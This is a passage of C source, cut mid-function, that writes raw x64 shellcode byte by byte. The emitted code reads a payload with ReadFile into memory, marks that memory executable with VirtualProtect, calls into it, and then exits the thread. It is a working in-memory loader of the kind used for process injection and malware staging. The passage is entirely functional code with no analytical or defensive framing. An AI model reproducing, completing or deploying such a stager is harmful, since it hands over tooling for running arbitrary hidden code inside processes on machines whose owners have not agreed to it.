    ebytes(&e, (const unsigned char *)"\x50\x5A", 2); /* push rax; pop rdx */
    ebytes(&e, (const unsigned char *)"\x41\x56\x59", 3); /* push r14; pop rcx */
    ebytes(&e, (const unsigned char *)"\x4C\x8D\x4C\x24\x38", 5); /* lea r9, [rsp+0x38] */
    e_set_rax(&e, 0); ebytes(&e, (const unsigned char *)"\x48\x89\x44\x24\x20", 5);
    ebytes(&e, (const unsigned char *)"\xFF\x54\x24\x58", 4); /* call qword [rsp+0x58] (ReadFile) */
    ebytes(&e, (const unsigned char *)"\x48\x85\xC0", 3); /* test rax, rax */
    ebytes(&e, (const unsigned char *)"\x74\x00", 2); int jz2 = e.n - 1;
    ebytes(&e, (const unsigned char *)"\x48\x8B\x44\x24\x38", 5); /* mov rax, [rsp+0x38] */
    ebytes(&e, (const unsigned char *)"\x48\x85\xC0", 3);
    ebytes(&e, (const unsigned char *)"\x74\x00", 2); int jz3 = e.n - 1;
    ebytes(&e, (const unsigned char *)"\x48\x01\x44\x24\x40", 5); /* add [rsp+0x40], rax */
    e8(&e, 0xEB); e8(&e, (unsigned char)((loopStart - (e.n + 1)) & 0xFF));

    int afterRead = e.n;
    e.p[jz1] = (unsigned char)((afterRead - (jz1 + 1)) & 0xFF);
    e.p[jz2] = (unsigned char)((afterRead - (jz2 + 1)) & 0xFF);
    e.p[jz3] = (unsigned char)((afterRead - (jz3 + 1)) & 0xFF);

    e_status16(&e, 0x53544132ULL, writeFileVA, 1); /* status 2: read loop done, value = totalRead */

    /* VirtualProtect(r13, totalRead, PAGE_EXECUTE_READ=0x20, &oldProt@[rsp+0x48]) */
    ebytes(&e, (const unsigned char *)"\x41\x55\x59", 3); /* push r13; pop rcx */
    ebytes(&e, (const unsigned char *)"\x48\x8B\x54\x24\x40", 5); /* mov rdx, [rsp+0x40] */
    e_set_rax(&e, 0x20ULL); ebytes(&e, (const unsigned char *)"\x50\x41\x58", 3); /* pop r8 */
    ebytes(&e, (const unsigned char *)"\x4C\x8D\x4C\x24\x48", 5); /* lea r9, [rsp+0x48] */
    e_set_rax(&e, virtualProtectVA); ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);

    ebytes(&e, (const unsigned char *)"\x48\x31\xC9", 3); /* xor rcx, rcx (NULL param like thread start) */
    ebytes(&e, (const unsigned char *)"\x41\xFF\xD5", 3); /* call r13 */

    ebytes(&e, (const unsigned char *)"\x48\x31\xC9", 3); /* xor rcx, rcx */
    e_set_rax(&e, exitThreadVA); ebytes(&e, (const unsigned char *)"\xFF\xD0", 2);
    ebytes(&e, (const unsigned char *)"\xEB\xFE", 2);
    return e.n;
}

#endif
